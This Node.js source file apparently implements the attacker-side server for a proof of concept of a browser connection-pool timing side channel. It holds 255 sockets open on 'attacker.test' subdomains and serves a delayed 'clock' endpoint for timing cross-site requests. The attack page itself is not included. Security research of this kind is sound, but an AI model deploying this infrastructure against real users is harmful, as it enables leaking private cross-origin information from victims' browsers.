const http = require('node:http');
const fs = require('node:fs');
const path = require('node:path');

const PORT = Number.parseInt(process.env.PORT || '80', 10);
const SOCKETLIMIT = 255;
const CLOCK_DELAY_MS = 500;
const HOLD_TIMEOUT_MS = 120000;
const ATTACKER_HOST = 'attacker.test';
const BLOCKER_HOST = 'sleep1234.attacker.test';
const COMPARATOR_HOST = 'ajjjjjjj.attacker.test';
const CLOCK_HOST = 'clock500.attacker.test';
const INDEX_HTML = fs.readFileSync(path.join(__dirname, 'public', 'index.html'));
const POC_HTML = fs.readFileSync(path.join(__dirname, 'public', 'poc.html'));
const HOLDER_HOSTS = new Set(Array.from({ length: SOCKETLIMIT }, (_, index) => `${index}.attacker.test`));

function hostOf(req) {
  return String(req.headers.host || '').toLowerCase().split(':')[0];
}

function send(res, status, headers, body = '') {
  const payload = Buffer.isBuffer(body) ? body : Buffer.from(String(body));
  res.writeHead(status, {
    'Content-Length': payload.length,
    ...headers
  });
  res.end(payload);
}

function hold(req, res) {
  const timer = setTimeout(() => {
    send(res, 204, {
      'Cache-Control': 'no-store'
    });
  }, HOLD_TIMEOUT_MS);

  req.once('close', () => {
    clearTimeout(timer);
  });
}

function delayedClock(res) {
  setTimeout(() => {
    send(res, 204, {
      'Cache-Control': 'no-store'
    });
  }, CLOCK_DELAY_MS);
}

function handleRequest(req, res) {
  const host = hostOf(req);
  const url = new URL(req.url, `http://${host || ATTACKER_HOST}`);

  if (host === ATTACKER_HOST && req.method === 'GET' && url.pathname === '/') {
    send(res, 200, {
      'Cache-Control': 'no-store',
      'Content-Type': 'text/html; charset=utf-8'
    }, INDEX_HTML);
    return;
  }

  if (host === ATTACKER_HOST && req.method === 'GET' && url.pathname === '/poc.html') {
    send(res, 200, {
      'Cache-Control': 'no-store',
      'Content-Type': 'text/html; charset=utf-8'
    }, POC_HTML);
    return;
  }

  if (host === ATTACKER_HOST && req.method === 'GET' && url.pathname === '/favicon.ico') {
    send(res, 204, {
      'Cache-Control': 'no-store'
    });
    return;
  }

  if ((HOLDER_HOSTS.has(host) || host === BLOCKER_HOST) && req.method === 'GET' && url.pathname === '/sleep1234') {
    hold(req, res);
    return;
  }

  if (host === COMPARATOR_HOST && req.method === 'GET' && url.pathname === '/ajjjjjjj') {
    send(res, 204, {
      'Cache-Control': 'no-store'
    });
    return;
  }

  if (host === CLOCK_HOST && req.method === 'GET' && url.pathname === '/clock500') {
    delayedClock(res);
    return;
  }

  if (url.pathname === '/healthz') {
    send(res, 200, {
      'Cache-Control': 'no-store',
      'Content-Type': 'text/plain; charset=utf-8'
    }, 'ok\n');
    return;
  }

  send(res, 404, {
    'Cache-Control': 'no-store',
    'Content-Type': 'text/plain; charset=utf-8'
  }, 'not found\n');
}

function createServer() {
  const server = http.createServer(handleRequest);
  server.maxConnections = 1024;
  server.requestTimeout = 0;
  server.headersTimeout = 0;
  server.keepAliveTimeout = 0;
  return server;
}

if (require.main === module) {
  createServer().listen(PORT, '0.0.0.0');
}

module.exports = {
  CLOCK_DELAY_MS,
  COMPARATOR_HOST,
  HOLDER_HOSTS,
  SOCKETLIMIT,
  createServer,
  handleRequest
};
